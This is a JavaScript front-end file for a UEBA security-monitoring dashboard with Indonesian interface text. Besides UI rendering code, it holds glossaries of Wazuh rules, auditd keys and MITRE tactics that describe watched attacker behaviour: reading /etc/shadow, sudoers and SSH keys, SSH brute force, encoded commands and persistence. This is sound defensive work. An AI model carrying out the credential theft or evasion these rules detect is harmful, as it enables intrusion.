      const mTxt = Array.isArray(tr.mitre_ids) && tr.mitre_ids.length ? ` <span class="mono text-[10.5px] text-red-700">[${escapeHtml(tr.mitre_ids.join(", "))}]</span>` : "";
      return `<div class="mono text-[11px] text-slate-700 bg-white border border-slate-200 rounded-lg px-2.5 py-1 break-all">${escapeHtml(tr.path || tr.root || "-")}${mTxt}</div>`;
    }).join("") + `</div>`;
  }
  if (tacticSeq.length > 0) {
    const seqText = tacticSeq.slice(0, 6).map(t => `${t.ts || ""} ${t.tactic || ""} (${t.mitre_id || ""})`.trim()).join(" -> ");
    chainHtml += `<div class="text-[11px] text-slate-600 pt-1"><b>Urutan Taktik:</b> ${escapeHtml(seqText)}</div>`;
  }
  if (omitted > 0) {
    chainHtml += `<div class="text-[11px] text-slate-500">+ ${omitted} aktivitas rutin lain tidak menaikkan skor risiko</div>`;
  }
  chainBox.innerHTML = chainHtml;

  const badgeClsMap = {
    DANGEROUS: "bg-red-100 text-red-700 border-red-200",
    AMBIGUOUS: "bg-amber-100 text-amber-800 border-amber-200",
    NOVEL: "bg-blue-100 text-blue-700 border-blue-200",
  };
  cmdsBox.innerHTML = attrCmds.slice(0, 15).map(ac => {
    const rlvl = String(ac.risk_level || "NOVEL").toUpperCase();
    const bCls = badgeClsMap[rlvl] || badgeClsMap.NOVEL;
    const drivers = [...(ac.score_drivers || []), ...(ac.triggered_features || []).slice(0, 3), ...(ac.mitre_ids || [])];
    const dLine = drivers.length ? `<div class="text-[10.5px] text-slate-600 mono mt-1">Naikkan: ${escapeHtml([...new Set(drivers)].join(" · "))}</div>` : "";
    const parTxt = ac.parent ? `${ac.parent} -> ${ac.process || ""}` : (ac.process || "-");
    return `
      <div class="rounded-xl border border-slate-200 bg-white p-2.5">
        <div class="flex flex-wrap items-center justify-between gap-1.5 mb-1">
          <div class="flex items-center gap-1.5">
            <span class="px-2 py-0.5 rounded-full border text-[10px] font-semibold ${bCls}">${escapeHtml(rlvl)}</span>
            <span class="mono text-[11px] text-slate-700">${escapeHtml(parTxt)}</span>
          </div>
          <span class="mono text-[10.5px] text-slate-400">${escapeHtml(ac.ts || "")}</span>
        </div>
        <div class="mono text-[11px] text-slate-900 break-all whitespace-pre-wrap">${escapeHtml(ac.cmd || "")}</div>
        ${dLine}
      </div>
    `;
  }).join("");
}

function renderFlyoutCommands() {
  const wrap = document.getElementById("insp-cmds");
  const cntBadge = document.getElementById("insp-cmds-count");
  const toolbar = document.getElementById("insp-cmds-toolbar");
  const btnExpand = document.getElementById("btn-cmds-expand-all");
  const btnMode = document.getElementById("btn-cmds-mode");
  if (!wrap) return;

  const list = Array.isArray(activeFlyoutCommands) ? activeFlyoutCommands : [];
  if (cntBadge) cntBadge.textContent = `${list.length} perintah`;
  if (toolbar) toolbar.classList.toggle("hidden", list.length === 0);
  if (btnExpand) btnExpand.textContent = flyoutCmdExpandAll ? "Ringkas Semua" : "Perluas Semua";
  if (btnMode) btnMode.textContent = flyoutCmdRawMode ? "Tampilan Rapi" : "Teks Mentah";

  wrap.innerHTML = "";
  if (list.length === 0) {
    wrap.innerHTML = `<div class="mono text-xs bg-slate-50 border border-slate-200 rounded-xl p-4 text-slate-500">(Tidak ada sampel command line pada jendela ini)</div>`;
    return;
  }

  if (flyoutCmdRawMode) {
    const pre = document.createElement("pre");
    pre.className = "mono text-[11.5px] leading-relaxed bg-slate-50 border border-slate-200 rounded-xl p-4 whitespace-pre-wrap cmd-wrap text-slate-800";
    pre.textContent = list.join("\n");
    wrap.appendChild(pre);
    return;
  }

  list.forEach((rawCmd, idx) => {
    const meta = formatForensicCommandEntry(rawCmd);
    let expanded = flyoutCmdExpandAll;

    const card = document.createElement("div");
    card.className = "rounded-xl border border-slate-200 bg-white p-3 space-y-2 shadow-[0_1px_2px_rgba(15,23,42,0.03)]";

    const hdr = document.createElement("div");
    hdr.className = "flex flex-wrap items-center justify-between gap-2";

    const left = document.createElement("div");
    left.className = "flex items-center gap-1.5 min-w-0 flex-1";
    const dirHtml = meta.dirHint
      ? `<span class="mono text-[10.5px] text-slate-400 truncate max-w-[230px]" title="${escapeHtml(meta.fullDir)}">${escapeHtml(meta.dirHint)}</span>`
      : "";
    const argPill = meta.isLong && meta.argCount
      ? `<span class="mono text-[10px] px-1.5 py-0.5 rounded bg-slate-100 text-slate-500 border border-slate-200/80 shrink-0">${meta.argCount} arg</span>`
      : "";
    left.innerHTML = `
      <span class="mono text-[10.5px] font-semibold text-slate-400 shrink-0">#${idx + 1}</span>
      <span class="mono text-[11px] font-semibold px-2 py-0.5 rounded-md border ${cmdToneBadgeClass(meta.tone)} shrink-0">${escapeHtml(meta.badge)}</span>
      ${argPill}
      ${dirHtml}
    `;

    const actions = document.createElement("div");
    actions.className = "flex items-center gap-1.5 shrink-0";

    const codeBox = document.createElement("div");
    codeBox.className = "mono text-[11.5px] leading-relaxed text-slate-800 bg-slate-50/90 border border-slate-100 rounded-lg px-2.5 py-2 whitespace-pre-wrap cmd-wrap";
    const syncBody = () => {
      codeBox.textContent = expanded ? meta.expandedLines.join("\n") : meta.compactText;
    };
    syncBody();

    if (meta.isLong) {
      const toggleBtn = document.createElement("button");
      toggleBtn.type = "button";
      toggleBtn.className = "text-[11px] font-medium text-blue-600 hover:text-blue-700 px-1.5 py-0.5 rounded hover:bg-blue-50 cursor-pointer";
      const syncToggleLabel = () => {
        toggleBtn.textContent = expanded ? "Ringkas ▴" : "Detail ▾";
      };
      syncToggleLabel();
      toggleBtn.addEventListener("click", () => {
        expanded = !expanded;
        syncToggleLabel();
        syncBody();
      });
      actions.appendChild(toggleBtn);
    }

    const copyBtn = document.createElement("button");
    copyBtn.type = "button";
    copyBtn.className = "text-[11px] font-medium text-slate-500 hover:text-slate-800 px-1.5 py-0.5 rounded hover:bg-slate-100 cursor-pointer";
    copyBtn.textContent = "Salin";
    copyBtn.addEventListener("click", async () => {
      try {
        await navigator.clipboard.writeText(meta.cleanText || meta.rawText);
        showToast(`Perintah #${idx + 1} disalin ke clipboard.`, "info");
      } catch {
        showToast("Gagal menyalin perintah.", "warn");
      }
    });
    actions.appendChild(copyBtn);

    hdr.appendChild(left);
    hdr.appendChild(actions);
    card.appendChild(hdr);
    card.appendChild(codeBox);
    wrap.appendChild(card);
  });
}

// ============================================================================
// KAMUS CATATAN INTERAKTIF (SUMBER DETEKSI, ATURAN WAZUH, MITRE, & KONTEKS)
// ============================================================================
const DETECTION_SOURCE_GLOSSARY = [
  {
    prefix: "PROFILING_BASELINE_INGESTION",
    title: "Profiling Baseline Ingestion (Fase Kalibrasi Awal)",
    body: "Akun belum mencapai status MATURE. Jendela aktivitas ini lolos pemeriksaan keamanan dasar dan sedang direkam untuk membangun profil perilaku normal akun.",
  },
  {
    prefix: "COLD_START_GUARD",
    title: "Cold-Start Guard (Aturan Heuristik + MITRE)",
    body: "Karena baseline akun masih dibangun, skor tidak hanya mengandalkan ML penuh tetapi dijaga aturan fitur berisiko tinggi (gagal login, akses sensitif, LOLBin) & signature MITRE ATT&CK.",
  },
  {
    prefix: "CONVERGENT_THREAT",
    title: "Convergent Threat (IForest + XGBoost Sepakat)",
    body: "Kedua model — deteksi anomali (Isolation Forest) dan klasifikasi serangan berlabel (XGBoost) — sama-sama memberi skor ancaman tinggi pada jendela ini.",
  },
  {
    prefix: "KNOWN_SIGNATURE",
    title: "Known Signature (XGBoost Dominan)",
    body: "Pola fitur sangat menyerupai skenario serangan berlabel yang sudah dipelajari XGBoost (bobot 85% XGBoost + 15% Isolation Forest).",
  },
  {
    prefix: "NOVEL_BEHAVIOR_ANOMALY",
    title: "Novel Behavior Anomaly (Isolation Forest Dominan)",
    body: "Perilaku menyimpang tajam dari baseline normal menurut Isolation Forest disertai indikator berdampak tinggi (High-Impact Z > 3 atau MITRE), berpotensi ancaman zero-day.",
  },
  {
    prefix: "BENIGN_BEHAVIOR_DRIFT",
    title: "Impact-Aware Benign Guard (False-Positive Suppression)",
    body: "Volume atau aktivitas dokumen berbeda dari kebiasaan, tetapi 0 fitur High-Impact yang menyimpang dan 0 indikator MITRE; skor diredam ke zona aman (NORMAL <= 55.0).",
  },
  {
    prefix: "EARLY_BEHAVIOR_DRIFT",
    title: "Early Behavior Drift (Zona Pengawasan Notice)",
    body: "Terdapat penyimpangan perilaku ringan–sedang (65.0–78.4) yang dicatat pada zona Notice untuk pemantauan tanpa memicu peringatan kritis.",
  },
  {
    prefix: "NORMAL_BASELINE",
    title: "Baseline Perilaku Normal",
    body: "Aktivitas berada dalam rentang wajar profil pengguna menurut Isolation Forest maupun XGBoost.",
  },
];

const WAZUH_RULE_GLOSSARY = {
  "5402": "Linux Sudo: eksekusi sudo menuju hak root berhasil dijalankan (syslog_rules).",
  "5403": "Linux Sudo: pengguna menjalankan sudo untuk pertama kali pada host ini.",
  "5404": "Linux Sudo: tiga kali percobaan gagal menjalankan perintah sudo.",
  "5405": "Linux Sudo: pengguna tidak berizin mencoba menjalankan perintah sudo.",
  "5501": "Linux PAM: sesi login pengguna baru dibuka.",
  "5503": "Linux PAM: kegagalan autentikasi login pengguna.",
  "5551": "Linux PAM: beberapa kali login gagal dalam rentang waktu singkat.",
  "5710": "OpenSSH (sshd): percobaan login memakai nama pengguna yang tidak ada.",
  "5712": "OpenSSH (sshd): pola brute-force SSH memakai akun yang tidak valid.",
  "5715": "OpenSSH (sshd): autentikasi SSH berhasil (kunci publik atau kata sandi).",
  "5763": "OpenSSH (sshd): pola brute-force SSH dengan autentikasi gagal berulang.",
  "80784": "Linux Auditd Watch: akses baca/tulis pada berkas atau direktori yang dipantau.",
  "80792": "Linux Auditd Command: eksekusi program atau perintah terminal tercatat oleh auditd (SYSCALL/EXECVE).",
  "60106": "Windows Security (EID 4624): Windows Logon Success.",
  "60109": "Windows Security: akun pengguna diaktifkan atau baru dibuat.",
  "60118": "Windows Security (EID 4624): Windows Workstation Logon Success.",
  "60119": "Windows Security: login pertama kali pengguna pada sistem Windows ini.",
  "60122": "Windows Security (EID 4625): kegagalan logon Windows (akun tidak dikenal atau kata sandi salah).",
  "60137": "Windows Security (EID 4634): sesi pengguna Windows berakhir (Logoff).",
  "61603": "Windows Sysmon (EID 1): pembuatan proses baru beserta jalur executable & baris perintah.",
  "61605": "Windows Sysmon (EID 3): koneksi jaringan keluar/masuk terdeteksi pada proses endpoint.",
  "67023": "Windows Security Baseline: akun non-service melakukan logoff.",
  "67027": "Windows Security (EID 4688): proses baru dibuat oleh sistem/pengguna.",
  "67028": "Windows Security (EID 4672): hak istimewa khusus (Special Privileges) diberikan pada logon baru.",
  "92032": "Wazuh Sysmon Detection: eksekusi shell cmd/PowerShell Windows yang mencurigakan.",
  "92036": "Wazuh Sysmon Detection: biner dijalankan melalui Windows cmd shell.",
  "92041": "Wazuh Sysmon Detection: nilai berpola Base64/enkripsi ditambahkan ke kunci Registry atau transfer mencurigakan.",
  "92052": "Wazuh Sysmon Detection: Windows command prompt dijalankan oleh proses induk tidak lazim.",
  "92213": "Wazuh Sysmon EID 11: berkas executable dibuat di direktori rawan malware (mis. Temp/AppData).",
  "ueba_exec": "Kunci Auditd UEBA: pemantauan eksekusi biner & perintah shell interaktif di Linux.",
  "ueba_sensitive": "Kunci Auditd UEBA: pemantauan akses terhadap berkas sensitif (/etc/shadow, /etc/sudoers, kunci SSH).",
  "ueba_persist": "Kunci Auditd UEBA: pemantauan modifikasi mekanisme persistensi (cron, systemd, atau otorisasi akun).",
  "ueba_temp_exec": "Kunci Auditd UEBA: pemantauan eksekusi program dari folder sementara (/tmp, /var/tmp, /dev/shm).",
};

const MITRE_TACTIC_NOTES = {
  "Credential Access": "Upaya mencuri, menebak (brute force), atau membaca berkas/kunci kredensial sistem.",
  "Execution": "Eksekusi kode, skrip PowerShell, atau shell interpreter berbahaya pada endpoint.",
  "Persistence": "Mempertahankan akses jangka panjang lewat cron, Scheduled Task, Service, Registry Run, atau akun baru.",
  "Privilege Escalation": "Meningkatkan hak akses (mis. penyalahgunaan sudo atau akun istimewa).",
  "Defense Evasion": "Menghindari deteksi melalui obfuskasi, Base64/EncodedCommand, atau eksekusi dari direktori tersembunyi.",
  "Discovery": "Enumerasi sistem, akun, jaringan, atau direktori untuk memetakan lingkungan target.",
  "Collection": "Mengumpulkan & mengarsipkan berkas sensitif (tar/zip) sebelum dipindahkan.",
  "Exfiltration": "Mengirim/membocorkan data keluar host (mis. HTTP POST atau transfer jaringan).",
  "Command and Control": "Mengunduh payload/tool lanjutan atau berkomunikasi dengan server kendali eksternal.",
  "Lateral Movement": "Berpindah ke host lain menggunakan kredensial eksplisit atau layanan remote.",
};

function describeDetectionSource(src) {
  const clean = String(src || "").trim();
  if (!clean || clean === "--") {
    return { cat: "Sumber Deteksi", title: "Belum Tersedia", body: "Belum ada sumber deteksi tercatat pada evaluasi ini." };
  }
  const hit = DETECTION_SOURCE_GLOSSARY.find(item => clean.toUpperCase().startsWith(item.prefix));
  if (hit) {
    return { cat: "Sumber Deteksi", title: hit.title, body: hit.body };
  }
  return {
    cat: "Sumber Deteksi",
    title: clean,
    body: "Jalur keputusan model yang menghasilkan skor risiko gabungan pada jendela waktu 1 jam ini.",
  };
}

function describeWazuhRule(ruleCode) {
  const code = String(ruleCode || "").trim();
  if (!code) {
    return { cat: "Aturan Wazuh", title: "Tanpa Rule Spesifik", body: "Tidak ada rule ID Wazuh atau kunci auditd khusus yang dilampirkan." };
  }
  if (WAZUH_RULE_GLOSSARY[code]) {
    return { cat: code.startsWith("ueba_") ? "Auditd Key" : `Rule Wazuh #${code}`, title: code, body: WAZUH_RULE_GLOSSARY[code] };
  }
  if (/^616\d{2}$/.test(code)) {
    return { cat: `Rule Wazuh #${code}`, title: `Sysmon Event (${code})`, body: "Aturan bawaan Wazuh untuk telemetri Microsoft Sysmon pada endpoint Windows." };
  }
  if (/^(601|670)\d{2}$/.test(code)) {
    return { cat: `Rule Wazuh #${code}`, title: `Windows Security (${code})`, body: "Aturan bawaan Wazuh untuk EventLog Security Windows (EventChannel)." };
  }
  if (/^92\d{3}$/.test(code)) {
    return { cat: `Rule Wazuh #${code}`, title: `Windows Threat Hunting (${code})`, body: "Aturan analitik lanjutan Wazuh untuk perilaku Sysmon berisiko di Windows." };
  }
  if (/^807\d{2}$/.test(code)) {
    return { cat: `Rule Wazuh #${code}`, title: `Linux Auditd (${code})`, body: "Aturan Wazuh untuk pencatatan aktivitas kernel Linux auditd." };
  }
  if (/^57\d{2}$/.test(code)) {
    return { cat: `Rule Wazuh #${code}`, title: `Linux OpenSSH (${code})`, body: "Aturan Wazuh untuk pemantauan koneksi dan autentikasi daemon SSH (sshd)." };
  }
  if (/^(54|55)\d{2}$/.test(code)) {
    return { cat: `Rule Wazuh #${code}`, title: `Linux Auth / Sudo (${code})`, body: "Aturan Wazuh untuk aktivitas autentikasi PAM atau eskalasi perintah sudo di Linux." };
  }
  return {
    cat: "Aturan Wazuh",
    title: code,
    body: "Kode aturan Wazuh / tag pemantauan endpoint yang ikut terekam di jendela evaluasi ini.",
  };
}

function describeMitreBadge(mitreObj) {
  const tactic = String(mitreObj.tactic || "");
  const tacticNote = MITRE_TACTIC_NOTES[tactic] || "Teknik perilaku yang dipetakan secara kontekstual oleh UEBA.";
  return {
    cat: `MITRE ATT&CK · ${tactic || "Teknik"}`,
    title: `${mitreObj.technique_id} — ${mitreObj.name}`,
    body: `${tacticNote} | Indikator terpicu: ${mitreObj.matched_indicator || "-"}`,
  };
}

function setTipAttributes(el, info) {
  if (!el || !info) return;
  el.classList.add("ueba-tip-trigger");
  el.setAttribute("tabindex", "0");
  el.setAttribute("data-tip-cat", info.cat || "Catatan");
  el.setAttribute("data-tip-title", info.title || "");
  el.setAttribute("data-tip-body", info.body || "");
  el.removeAttribute("title");
}

function tipAttrsHtml(info) {
  return `data-tip-cat="${escapeHtml(info.cat || "Catatan")}" data-tip-title="${escapeHtml(info.title || "")}" data-tip-body="${escapeHtml(info.body || "")}" tabindex="0"`;
}

let activeTipTrigger = null;

function hideForensicPopover() {
  const pop = document.getElementById("ueba-popover");
  if (!pop) return;
  pop.classList.remove("visible");
  pop.setAttribute("aria-hidden", "true");
  activeTipTrigger = null;
}

function showForensicPopover(triggerEl) {
  const pop = document.getElementById("ueba-popover");
  if (!pop || !triggerEl) return;
  const cat = triggerEl.getAttribute("data-tip-cat") || "";
  const title = triggerEl.getAttribute("data-tip-title") || "";
  const body = triggerEl.getAttribute("data-tip-body") || "";
  if (!body && !title) return;

  pop.innerHTML = `
    ${cat ? `<div class="mono text-[10px] uppercase tracking-wider text-sky-300 font-semibold mb-0.5">${escapeHtml(cat)}</div>` : ""}
    ${title ? `<div class="font-semibold text-white mb-1">${escapeHtml(title)}</div>` : ""}
    <div class="text-slate-300 leading-relaxed">${escapeHtml(body)}</div>
  `;
  pop.classList.add("visible");
  pop.setAttribute("aria-hidden", "false");
  activeTipTrigger = triggerEl;

  const rect = triggerEl.getBoundingClientRect();
  const popRect = pop.getBoundingClientRect();
  const margin = 10;
  let left = rect.left + (rect.width / 2) - (popRect.width / 2);
  left = Math.max(margin, Math.min(window.innerWidth - popRect.width - margin, left));

  let top = rect.top - popRect.height - 8;
  if (top < margin) {
    top = rect.bottom + 8;
  }
  top = Math.max(margin, Math.min(window.innerHeight - popRect.height - margin, top));

  pop.style.left = `${Math.round(left)}px`;
  pop.style.top = `${Math.round(top)}px`;
}

function initForensicPopovers() {
  if (window.__uebaPopoversBound) return;
  window.__uebaPopoversBound = true;

  document.addEventListener("mouseover", e => {
    const trig = e.target?.closest?.(".ueba-tip-trigger");
    if (trig) showForensicPopover(trig);
  });
  document.addEventListener("mouseout", e => {
    const trig = e.target?.closest?.(".ueba-tip-trigger");
    if (trig && (!e.relatedTarget || !trig.contains(e.relatedTarget))) {
      hideForensicPopover();
    }
  });
  document.addEventListener("focusin", e => {
    const trig = e.target?.closest?.(".ueba-tip-trigger");
    if (trig) showForensicPopover(trig);
  });
  document.addEventListener("focusout", e => {
    const trig = e.target?.closest?.(".ueba-tip-trigger");
    if (trig) hideForensicPopover();
  });
  document.addEventListener("click", e => {
    const trig = e.target?.closest?.(".ueba-tip-trigger");
    const isTouchDevice = Boolean(window.matchMedia && window.matchMedia("(hover: none), (pointer: coarse)").matches);
    if (trig && (trig.closest("#flyout") || isTouchDevice)) {
      e.stopPropagation();
      if (activeTipTrigger === trig) hideForensicPopover();
      else showForensicPopover(trig);
    } else if (!trig) {
      hideForensicPopover();
    }
  });
  document.addEventListener("scroll", hideForensicPopover, true);
}

const DEFAULT_DISPLAY_TZ = "Asia/Makassar";

function formatTimestampInTz(isoStr, { tzName = DEFAULT_DISPLAY_TZ, compact = false, assumeUtcIfNaive = true } = {}) {
  if (!isoStr) return "";
  let raw = String(isoStr).trim();
  if (!raw) return "";
  if (/^\d{4}-\d{2}-\d{2} \d{2}:\d{2}/.test(raw)) {
    raw = raw.replace(" ", "T");
  }
  const hasTzSuffix = /(?:Z|[+-]\d{2}:?\d{2})$/i.test(raw);
  const isoCandidate = (!hasTzSuffix && assumeUtcIfNaive && /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}/.test(raw))
    ? `${raw}Z`
    : raw;
  const dt = new Date(isoCandidate);
  if (Number.isNaN(dt.getTime())) {
    const clean = String(isoStr).replace("T", " ");
    return compact ? (clean.length >= 16 ? clean.slice(5, 16) : clean) : clean.slice(0, 19);
  }
  try {
    const formatted = new Intl.DateTimeFormat("sv-SE", {
      timeZone: tzName || DEFAULT_DISPLAY_TZ,
      year: "numeric",
      month: "2-digit",
      day: "2-digit",
      hour: "2-digit",
      minute: "2-digit",
      second: "2-digit",
      hourCycle: "h23",
      hour12: false,
    }).format(dt);
    return compact ? formatted.slice(5, 16) : formatted.slice(0, 19);
  } catch (_e) {
    const clean = String(isoStr).replace("T", " ");
    return compact ? (clean.length >= 16 ? clean.slice(5, 16) : clean) : clean.slice(0, 19);
  }
}

function formatCompactTime(isoStr, tzName = DEFAULT_DISPLAY_TZ, assumeUtcIfNaive = true) {
  return formatTimestampInTz(isoStr, { tzName, compact: true, assumeUtcIfNaive });
}

function formatFullTime(isoStr, tzName = DEFAULT_DISPLAY_TZ, assumeUtcIfNaive = true) {
  return formatTimestampInTz(isoStr, { tzName, compact: false, assumeUtcIfNaive });
}

// ============================================================================
// TOAST NOTIFICATION OUI DARK (pengganti alert() browser)
// ============================================================================
function showToast(message, type = "info") {
  const container = document.getElementById("toast-container");
  if (!container) return;
  const el = document.createElement("div");
  const cls =
    type === "success" ? "toast-success" :
    type === "warn" ? "toast-warn" :
    type === "error" ? "toast-error" : "toast-info";
  el.className = `toast ${cls} pointer-events-auto`;
  el.textContent = message;
  container.appendChild(el);
  setTimeout(() => {
    el.style.opacity = "0";
    el.style.transition = "opacity 0.25s ease";
    setTimeout(() => el.remove(), 260);
  }, 3600);
}

// ============================================================================
// FILTER HELPERS
// ============================================================================
function matchesSearchQuery(item, rawQuery) {
  if (!rawQuery) return true;
  const q = rawQuery.trim().toLowerCase();
  if (!q) return true;
  const fe = item.forensic_evidence || {};
  const mitre = item.mitre_techniques || [];
  const hay = [
    item.evaluation_id,
    item.user_id,
    item.profile_baseline,
    item.host_assigned,
    item.severity_level,
    item.detection_source,
    item.alert_triage_status,
    mitre.map(m => `${m.technique_id} ${m.name} ${m.tactic}`).join(" "),
    (fe.triggered_wazuh_rules || []).join(" "),
    (fe.sample_command_lines || []).join(" "),
    item.window_start,
    item.window_end
  ].join(" ").toLowerCase();
  return hay.includes(q);
}

function matchesSeverityFilter(item, sevFilter) {
  if (!sevFilter || sevFilter === "ALL") return true;
  if (sevFilter === "ESCALATED") {
    return item.severity_level === "WARNING" || item.severity_level === "CRITICAL";
  }
  return item.severity_level === sevFilter;
}

function getBaseFilteredItems() {
  const agentFilter = document.getElementById("filter-agent")?.value || "ALL";
  const userFilter = document.getElementById("filter-user")?.value || "ALL";
  const rawQuery = document.getElementById("event-search")?.value || "";
  return currentTimelineItems.filter(it => {
    const itAgent = it.agent_id || it.host_assigned || "WIN-SIM-VM01";
    if (!runtimeUiPrefs.show_seed_events && agentFilter === "ALL") {
      if (itAgent === "WIN-SIM-VM01" || String(it.evaluation_id || "").startsWith("SEED-")) {
        return false;
      }
    }
    if (agentFilter !== "ALL" && itAgent !== agentFilter) return false;
    if (userFilter !== "ALL" && it.user_id !== userFilter) return false;
    return matchesSearchQuery(it, rawQuery);
  });
}

function matchesTriageQuickFilter(item, qFilter) {
  if (!qFilter || qFilter === "ALL") return true;
  const info = triageBadgeInfo(item);
  if (qFilter === "GREY_ZONE") {
    const sc = Number(item.ensemble_risk_score || 0);
    return info.code === "AUTO_CLEARED" && sc >= 45.0 && sc < 65.0;
  }
  return info.code === qFilter;
}

function getFilteredItems() {
  const sevFilter = document.getElementById("forensic-sev-filter")?.value || "ALL";
  return getBaseFilteredItems().filter(
    it => matchesSeverityFilter(it, sevFilter) && matchesTriageQuickFilter(it, activeTriageQuickFilter)
  );
}

function syncSeverityChip() {
  const sevFilter = document.getElementById("forensic-sev-filter")?.value || "ALL";
  const bar = document.getElementById("active-filters-bar");
  const label = document.getElementById("severity-chip-label");
  if (!bar || !label) return;
  if (sevFilter === "ALL") {
    bar.classList.add("hidden");
  } else {
    label.textContent = `Risiko: ${sevFilter}`;
    bar.classList.remove("hidden");
  }
}

// ============================================================================
// 0. DUAL-THEME (LIGHT / DARK) & SIDEBAR DRAWER CONTROLLER (FORTIFY360)
// ============================================================================
function getActiveTheme() {
  return document.documentElement.getAttribute("data-theme") === "dark" ? "dark" : "light";
}

function getChartTheme() {
  const isDark = getActiveTheme() === "dark";
  return {
    isDark,
    legendColor: isDark ? "#cbd5e1" : "#334155",
    tickColor: isDark ? "#8ea0bb" : "#64748b",
    gridMajor: isDark ? "rgba(148, 163, 184, 0.14)" : "#e2e8f0",
    gridMinor: isDark ? "rgba(148, 163, 184, 0.08)" : "#f1f5f9",
    tooltipBg: isDark ? "#0f172a" : "#ffffff",
    tooltipBorder: isDark ? "#314262" : "#cbd5e1",
    tooltipTitle: isDark ? "#f1f5f9" : "#0f172a",
    tooltipBody: isDark ? "#cbd5e1" : "#334155",
    pointBorder: isDark ? "#131b2c" : "#ffffff",
    donutBorder: isDark ? "#131b2c" : "#ffffff",
    ensColor: isDark ? "#60a5fa" : "#2563eb",
    ensBg: isDark ? "rgba(59, 130, 246, 0.14)" : "rgba(37, 99, 235, 0.08)",
    y1Tick: isDark ? "#34d399" : "#059669"
  };
}

function syncThemeToggleButtons(theme) {
  const isDark = theme === "dark";
  document.querySelectorAll(".theme-toggle-btn").forEach(btn => {
    const sun = btn.querySelector(".theme-icon-sun");
    const moon = btn.querySelector(".theme-icon-moon");
    const label = btn.querySelector(".theme-toggle-label");
    // In Dark mode show Sun ("Terang") to switch to Light; in Light mode show Moon ("Gelap") to switch to Dark
    if (sun) sun.classList.toggle("hidden", !isDark);
    if (moon) moon.classList.toggle("hidden", isDark);
    if (label) label.textContent = isDark ? "Terang" : "Gelap";
    btn.setAttribute("aria-pressed", isDark ? "true" : "false");
    btn.setAttribute("title", isDark ? "Beralih ke mode terang (Light)" : "Beralih ke mode gelap (Dark)");
  });
}

function applyChartsTheme() {
  const t = getChartTheme();
  const applyCommonScales = ch => {
    if (ch.options?.plugins?.legend?.labels) {
      ch.options.plugins.legend.labels.color = t.legendColor;
    }
    if (ch.options?.plugins?.tooltip) {
      ch.options.plugins.tooltip.backgroundColor = t.tooltipBg;
      ch.options.plugins.tooltip.borderColor = t.tooltipBorder;
      ch.options.plugins.tooltip.titleColor = t.tooltipTitle;
      ch.options.plugins.tooltip.bodyColor = t.tooltipBody;
    }
    if (ch.options?.scales?.x) {
      if (ch.options.scales.x.ticks) ch.options.scales.x.ticks.color = t.tickColor;
      if (ch.options.scales.x.grid) ch.options.scales.x.grid.color = t.gridMinor;
    }
    if (ch.options?.scales?.y) {
      if (ch.options.scales.y.ticks) ch.options.scales.y.ticks.color = t.tickColor;
      if (ch.options.scales.y.grid) ch.options.scales.y.grid.color = t.gridMajor;
    }
    if (ch.options?.scales?.y1?.ticks) {
      ch.options.scales.y1.ticks.color = t.y1Tick;
    }
  };

  if (timelineChartInstance) {
    applyCommonScales(timelineChartInstance);
    const ensDs = timelineChartInstance.data?.datasets?.[0];
    if (ensDs) {
      ensDs.borderColor = t.ensColor;
      ensDs.backgroundColor = t.ensBg;
      ensDs.pointBorderColor = t.pointBorder;
    }
    timelineChartInstance.update("none");
  }
  if (severityChartInstance) {
    applyCommonScales(severityChartInstance);
    const ds = severityChartInstance.data?.datasets?.[0];
    if (ds) ds.borderColor = t.donutBorder;
    severityChartInstance.update("none");
  }
  if (comparisonChartInstance) {
    applyCommonScales(comparisonChartInstance);
    const ensBar = comparisonChartInstance.data?.datasets?.[2];
    if (ensBar) ensBar.backgroundColor = t.ensColor;
    comparisonChartInstance.update("none");
  }
  if (baselineChartInstance) {
    applyCommonScales(baselineChartInstance);
    baselineChartInstance.update("none");
  }
  if (resourceTrendChartInstance) {
    applyCommonScales(resourceTrendChartInstance);
    resourceTrendChartInstance.update("none");
  }
}

function applyTheme(theme, persist = true) {
  const next = theme === "dark" ? "dark" : "light";
  document.documentElement.setAttribute("data-theme", next);
  document.documentElement.style.colorScheme = next;
  const meta = document.querySelector('meta[name="theme-color"]');
  if (meta) meta.setAttribute("content", next === "dark" ? "#0b101b" : "#f4f6fa");
  if (persist) {
    try { localStorage.setItem("ueba_theme", next); } catch (e) {}
  }
  syncThemeToggleButtons(next);
  applyChartsTheme();
  buildModelButtonStyles();
}

function openMobileSidebar() {
  document.getElementById("app-sidebar")?.classList.add("open");
  document.getElementById("sidebar-backdrop")?.classList.remove("hidden");
}

function closeMobileSidebar() {
  document.getElementById("app-sidebar")?.classList.remove("open");
  document.getElementById("sidebar-backdrop")?.classList.add("hidden");
}

function initThemeAndSidebar() {
  syncThemeToggleButtons(getActiveTheme());
  document.querySelectorAll(".theme-toggle-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      const next = getActiveTheme() === "dark" ? "light" : "dark";
      applyTheme(next, true);
    });
  });

  document.getElementById("btn-sidebar-toggle")?.addEventListener("click", openMobileSidebar);
  document.getElementById("btn-sidebar-close")?.addEventListener("click", closeMobileSidebar);
  document.getElementById("sidebar-backdrop")?.addEventListener("click", closeMobileSidebar);
  document.addEventListener("keydown", e => {
    if (e.key === "Escape") closeMobileSidebar();
  });
}

// ============================================================================
// 1. NAVIGASI SIDEBAR, HEADER BREADCRUMB & FLYOUT (RINGKASAN vs JSON)
// ============================================================================
function switchView(viewName) {
  if ((viewName === "settings" || viewName === "apikeys") && !isSuperAdmin()) {
    showToast("Akses menu Pengaturan & API Key terkunci khusus untuk peran super_admin.", "warn");
    viewName = "dashboard";
  }
  document.querySelectorAll(".view").forEach(sec => sec.classList.add("hidden"));
  const target = document.getElementById(`view-${viewName}`);
  if (target) target.classList.remove("hidden");

  document.querySelectorAll(".nav-link[data-view]").forEach(btn => {
    const isActive = btn.getAttribute("data-view") === viewName;
    btn.classList.toggle("active", isActive);
  });
  if (window.innerWidth < 1024) closeMobileSidebar();
  document.querySelectorAll(".tab[data-view]").forEach(btn => {
    btn.classList.toggle("active", btn.getAttribute("data-view") === viewName);
  });

  const crumb = document.getElementById("crumb-current");
  if (crumb) crumb.textContent = VIEW_LABELS[viewName] || "Dashboard";

  const meta = VIEW_META[viewName] || VIEW_META.dashboard;
  const headingEl = document.getElementById("page-heading");
  const subtitleEl = document.getElementById("page-subtitle");
  if (headingEl) headingEl.textContent = meta.heading;
  if (subtitleEl) subtitleEl.textContent = meta.subtitle;

  const filterBar = document.getElementById("global-filter-bar");
  if (filterBar) filterBar.classList.toggle("hidden", !meta.showFilterBar);

